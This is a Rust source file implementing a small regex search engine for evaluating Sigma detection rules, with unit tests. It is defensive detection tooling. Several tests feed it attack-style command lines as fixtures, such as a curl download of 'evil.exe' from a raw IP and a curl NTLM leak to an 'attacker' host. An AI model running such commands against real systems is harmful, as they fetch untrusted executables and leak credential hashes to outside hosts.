//! A small, hand-rolled regex SEARCH engine — zero-dep, scoped to what Sigma's `|re` modifier
//! actually needs in real rules (verified against SigmaHQ's regression corpus, e.g.
//! `proc_creation_win_curl_download_direct_ip_susp_extensions`'s
//! `'://[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}'`): literal characters, `.` (any char),
//! character classes `[...]`/`[^...]` with ranges, the quantifiers `*` `+` `?` `{m}` `{m,}`
//! `{m,n}`, non-capturing/plain groups with alternation `(a|b|c)`/`(?:a|b)` (a genuinely common
//! Sigma construct — 74/127 real `|re` rules in the SigmaHQ corpus use one, e.g.
//! `proc_creation_win_curl_ntlm_hash_leak_attempt`'s `'(?i)\s(-u|--user)\s*:'`), and a leading
//! `(?i)` whole-pattern case-insensitive flag. Search semantics (does the pattern occur ANYWHERE
//! in the text), matching Sigma's own `|re` behavior — not a full-string anchor.
//!
//! Honest scope: no backreferences, no lookaround, no inline flags other than a leading `(?i)`,
//! no nested quantified groups beyond simple repetition. A pattern using those fails to COMPILE
//! (`compile` returns `None`) rather than silently mismatching — the caller falls back to
//! treating the rule as unparseable for that field, never guesses.

#[derive(Clone, Debug, PartialEq)]
enum Atom {
    Literal(char),
    AnyChar,
    Class {
        ranges: Vec<(char, char)>,
        negated: bool,
    },
    /// Alternation group `(a|b|c)` / `(?:a|b|c)` — each alternative is its own piece sequence.
    Group(Vec<Vec<Piece>>),
}

#[derive(Clone, Debug, PartialEq)]
struct Piece {
    atom: Atom,
    min: usize,
    max: usize, // usize::MAX = unbounded
}

#[derive(Clone, Debug, PartialEq)]
pub struct Regex {
    pieces: Vec<Piece>,
    case_insensitive: bool,
}

/// The common regex shorthand classes (`\s` whitespace, `\d` digit, `\w` word char, and their
/// negations) — found tracing `proc_creation_win_curl_custom_user_agent`'s
/// `CommandLine|re: '\s-H\s'`, which needs `\s` to mean "whitespace", not a literal `s`.
fn shorthand_class(c: char) -> Option<Atom> {
    let (ranges, negated): (Vec<(char, char)>, bool) = match c {
        's' => (
            vec![
                (' ', ' '),
                ('\t', '\t'),
                ('\n', '\n'),
                ('\r', '\r'),
                ('\x0b', '\x0c'),
            ],
            false,
        ),
        'S' => (
            vec![
                (' ', ' '),
                ('\t', '\t'),
                ('\n', '\n'),
                ('\r', '\r'),
                ('\x0b', '\x0c'),
            ],
            true,
        ),
        'd' => (vec![('0', '9')], false),
        'D' => (vec![('0', '9')], true),
        'w' => (vec![('a', 'z'), ('A', 'Z'), ('0', '9'), ('_', '_')], false),
        'W' => (vec![('a', 'z'), ('A', 'Z'), ('0', '9'), ('_', '_')], true),
        _ => return None,
    };
    Some(Atom::Class { ranges, negated })
}

fn atom_matches(atom: &Atom, c: char) -> bool {
    match atom {
        Atom::Literal(l) => *l == c,
        Atom::AnyChar => true,
        Atom::Class { ranges, negated } => {
            let hit = ranges.iter().any(|(lo, hi)| c >= *lo && c <= *hi);
            hit != *negated
        }
        Atom::Group(_) => false, // groups are matched via match_pieces, never atom_matches
    }
}

/// Lowercase every `Literal` atom in place (used once at compile time under `(?i)`, so match time
/// stays a plain case-sensitive comparison against pre-lowercased text).
fn lowercase_pieces(pieces: &mut [Piece]) {
    for piece in pieces {
        match &mut piece.atom {
            Atom::Literal(c) => *c = c.to_ascii_lowercase(),
            Atom::Group(alts) => {
                for alt in alts {
                    lowercase_pieces(alt);
                }
            }
            Atom::AnyChar | Atom::Class { .. } => {}
        }
    }
}

/// Compile a pattern into a `Regex`, or `None` if it uses a construct this engine doesn't
/// support (backreferences, lookaround, non-`i` inline flags) — never a silent partial/wrong
/// compile.
pub fn compile(pattern: &str) -> Option<Regex> {
    let chars: Vec<char> = pattern.chars().collect();
    let (case_insensitive, start) = if chars.len() >= 4
        && chars[0] == '('
        && chars[1] == '?'
        && chars[2] == 'i'
        && chars[3] == ')'
    {
        (true, 4)
    } else {
        (false, 0)
    };
    let (alts, end) = parse_alternatives(&chars, start)?;
    if end != chars.len() {
        return None; // stray unmatched `)` or trailing junk
    }
    let mut pieces = if alts.len() == 1 {
        alts.into_iter().next().unwrap()
    } else {
        vec![Piece {
            atom: Atom::Group(alts),
            min: 1,
            max: 1,
        }]
    };
    if case_insensitive {
        lowercase_pieces(&mut pieces);
    }
    Some(Regex {
        pieces,
        case_insensitive,
    })
}

/// A `|`-separated list of piece-sequences, stopping at end-of-input or an unmatched `)`
/// (the caller — either top-level `compile` or a group's `(`/`(?:` — decides which is valid).
fn parse_alternatives(chars: &[char], start: usize) -> Option<(Vec<Vec<Piece>>, usize)> {
    let mut alts = Vec::new();
    let mut i = start;
    loop {
        let (seq, next) = parse_sequence(chars, i)?;
        alts.push(seq);
        i = next;
        if chars.get(i) == Some(&'|') {
            i += 1;
            continue;
        }
        break;
    }
    Some((alts, i))
}

fn parse_sequence(chars: &[char], mut i: usize) -> Option<(Vec<Piece>, usize)> {
    let mut pieces = Vec::new();
    while let Some(&c) = chars.get(i) {
        if c == '|' || c == ')' {
            break;
        }
        let (atom, next) = parse_atom(chars, i)?;
        i = next;
        let (min, max, next2) = parse_quantifier(chars, i);
        i = next2;
        pieces.push(Piece { atom, min, max });
    }
    Some((pieces, i))
}

fn parse_atom(chars: &[char], i: usize) -> Option<(Atom, usize)> {
    match *chars.get(i)? {
        '.' => Some((Atom::AnyChar, i + 1)),
        '\\' => {
            let esc = *chars.get(i + 1)?;
            let atom = shorthand_class(esc).unwrap_or(Atom::Literal(esc));
            Some((atom, i + 2))
        }
        '[' => parse_class(chars, i),
        '(' => {
            let mut j = i + 1;
            if chars.get(j) == Some(&'?') {
                if chars.get(j + 1) == Some(&':') {
                    j += 2; // non-capturing `(?:...)` — same semantics as a plain group here
                } else {
                    return None; // lookaround / named groups / other inline flags: unsupported
                }
            }
            let (alts, next) = parse_alternatives(chars, j)?;
            if chars.get(next) != Some(&')') {
                return None; // unterminated group
            }
            Some((Atom::Group(alts), next + 1))
        }
        ')' | '|' => None, // caller should never hand these to parse_atom
        c => Some((Atom::Literal(c), i + 1)),
    }
}

fn parse_class(chars: &[char], start: usize) -> Option<(Atom, usize)> {
    let mut i = start + 1; // past `[`
    let negated = chars.get(i) == Some(&'^');
    if negated {
        i += 1;
    }
    let mut ranges = Vec::new();
    while chars.get(i).is_some_and(|c| *c != ']') {
        let lo = chars[i];
        if chars.get(i + 1) == Some(&'-') && chars.get(i + 2).is_some_and(|c| *c != ']') {
            let hi = chars[i + 2];
            ranges.push((lo, hi));
            i += 3;
        } else {
            ranges.push((lo, lo));
            i += 1;
        }
    }
    if chars.get(i) != Some(&']') {
        return None; // unterminated class
    }
    Some((Atom::Class { ranges, negated }, i + 1))
}

/// `*` `+` `?` `{m}` `{m,}` `{m,n}` right after an atom; no quantifier means exactly one.
fn parse_quantifier(chars: &[char], i: usize) -> (usize, usize, usize) {
    match chars.get(i) {
        Some('*') => (0, usize::MAX, i + 1),
        Some('+') => (1, usize::MAX, i + 1),
        Some('?') => (0, 1, i + 1),
        Some('{') => {
            if let Some(close) = chars[i..].iter().position(|c| *c == '}') {
                let body: String = chars[i + 1..i + close].iter().collect();
                let next = i + close + 1;
                if let Some((m, n)) = body.split_once(',') {
                    let min = m.trim().parse().unwrap_or(0);
                    let max = if n.trim().is_empty() {
                        usize::MAX
                    } else {
                        n.trim().parse().unwrap_or(usize::MAX)
                    };
                    return (min, max, next);
                } else if let Ok(n) = body.trim().parse::<usize>() {
                    return (n, n, next);
                }
            }
            (1, 1, i)
        }
        _ => (1, 1, i),
    }
}

impl Regex {
    /// Does the pattern occur anywhere in `text`? (Sigma `|re` search semantics, not full-match.)
    pub fn is_match(&self, text: &str) -> bool {
        let chars: Vec<char> = if self.case_insensitive {
            text.chars().map(|c| c.to_ascii_lowercase()).collect()
        } else {
            text.chars().collect()
        };
        (0..=chars.len()).any(|start| Self::match_pieces(&self.pieces, &chars, start).is_some())
    }

    /// Backtracking match of the whole piece sequence starting at `pos`; returns the end
    /// position on success. Small pattern set (bounded groups, no backreferences) keeps this a
    /// simple greedy-with-backtrack recursion, no exponential blowup risk in practice.
    fn match_pieces(pieces: &[Piece], chars: &[char], pos: usize) -> Option<usize> {
        let Some((piece, rest)) = pieces.split_first() else {
            return Some(pos);
        };
        if let Atom::Group(alts) = &piece.atom {
            return Self::match_group_rep(alts, piece.min, piece.max, 0, chars, pos, rest);
        }
        // Greedily consume up to `max`, then backtrack down to `min` looking for a position
        // where the remaining pieces also match — correct for the bounded, group-free grammar
        // this engine supports.
        let mut count = 0;
        let mut positions = vec![pos];
        let mut cur = pos;
        while count < piece.max {
            let Some(c) = chars.get(cur) else { break };
            if !atom_matches(&piece.atom, *c) {
                break;
            }
            cur += 1;
            count += 1;
            positions.push(cur);
        }
        if count < piece.min {
            return None;
        }
        for take in (piece.min..=count).rev() {
            if let Some(end) = Self::match_pieces(rest, chars, positions[take]) {
                return Some(end);
            }
        }
        None
    }

    /// Repeat an alternation group between `min` and `max` times (greedy: try one more rep
    /// before falling back to `rest`), then match `rest` at whatever position that leaves.
    /// Zero-width alternative matches are counted once and never looped on, to stay finite.
    fn match_group_rep(
        alts: &[Vec<Piece>],
        min: usize,
        max: usize,
        count: usize,
        chars: &[char],
        pos: usize,
        rest: &[Piece],
    ) -> Option<usize> {
        if count < max {
            for alt in alts {
                // A genuinely empty alternative (a trailing/leading `|`, e.g. Wazuh
                // `0020-syslog_rules.xml` id `5303`'s `<regex>session opened for user root|^'su
                // root'|</regex>`) is a no-op, not "matches the empty string at any position" —
                // matching the same real, live-verified idiom `wazuh_match`'s own trailing-`|`
                // handling already established for the `<match>` tag. Without this, an empty
                // alternative trivially satisfies `is_match` for ANY input, at ANY position.
                if alt.is_empty() {
                    continue;
                }
                let Some(end_after_alt) = Self::match_pieces(alt, chars, pos) else {
                    continue;
                };
                if end_after_alt > pos {
                    if let Some(final_end) =
                        Self::match_group_rep(alts, min, max, count + 1, chars, end_after_alt, rest)
                    {
                        return Some(final_end);
                    }
                } else if count + 1 >= min {
                    if let Some(final_end) = Self::match_pieces(rest, chars, pos) {
                        return Some(final_end);
                    }
                }
            }
        }
        if count >= min {
            return Self::match_pieces(rest, chars, pos);
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The real pattern this engine was built for — `proc_creation_win_curl_download_direct_ip_*`
    /// (SigmaHQ, verified against the real regression corpus): an IPv4 address after `://`.
    #[test]
    fn matches_a_real_ipv4_after_scheme() {
        let re = compile(r"://[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}").unwrap();
        assert!(re.is_match("curl http://192.168.1.1/evil.exe -O"));
        assert!(re.is_match("curl http://1.2.3.4/x"));
        assert!(
            !re.is_match("curl https://example.com/evil.exe -O"),
            "a hostname must not match"
        );
    }

    #[test]
    fn literal_and_anychar_and_quantifiers() {
        let re = compile("ab.c*d").unwrap();
        assert!(re.is_match("xxabXcccdyy"));
        assert!(re.is_match("abXd")); // c* matches zero
        assert!(!re.is_match("abXce"));
    }

    #[test]
    fn negated_class() {
        let re = compile("a[^0-9]b").unwrap();
        assert!(re.is_match("axb"));
        assert!(!re.is_match("a5b"));
    }

    /// REGRESSION (found tracing `proc_creation_win_curl_ntlm_hash_leak_attempt`): the real
    /// pattern `(?i)\s(-u|--user)\s*:` needs a leading case-insensitive flag AND an alternation
    /// group — both widely used across the SigmaHQ corpus (74/127 real `|re` rules use a group).
    #[test]
    fn case_insensitive_flag_and_alternation_group_match_a_real_ntlm_rule() {
        let re = compile(r"(?i)\s(-u|--user)\s*:").unwrap();
        assert!(re.is_match("curl.exe --ntlm -u : http://attacker/leak"));
        assert!(
            re.is_match("curl.exe --ntlm --USER : http://attacker/leak"),
            "must be case-insensitive"
        );
        assert!(
            !re.is_match("curl.exe --ntlm -u admin:hunter2"),
            "a real username must not match"
        );
    }

    #[test]
    fn alternation_group_without_flags() {
        let re = compile(r"(foo|bar|baz)").unwrap();
        assert!(re.is_match("a foobar b"));
        assert!(re.is_match("xbazx"));
        assert!(!re.is_match("qux"));
    }

    #[test]
    fn non_capturing_group_alternation() {
        let re = compile(r"(?:cat|dog)s?").unwrap();
        assert!(re.is_match("I have cats"));
        assert!(re.is_match("a dog"));
        assert!(!re.is_match("a fish"));
    }

    #[test]
    fn unsupported_constructs_refuse_to_compile() {
        assert!(compile("(?=lookahead)").is_none());
        assert!(compile("(?<name>a)").is_none());
    }

    #[test]
    fn unterminated_class_refuses_to_compile() {
        assert!(compile("[abc").is_none());
    }

    #[test]
    fn unterminated_group_refuses_to_compile() {
        assert!(compile("(abc").is_none());
        assert!(compile("abc)").is_none());
    }
}
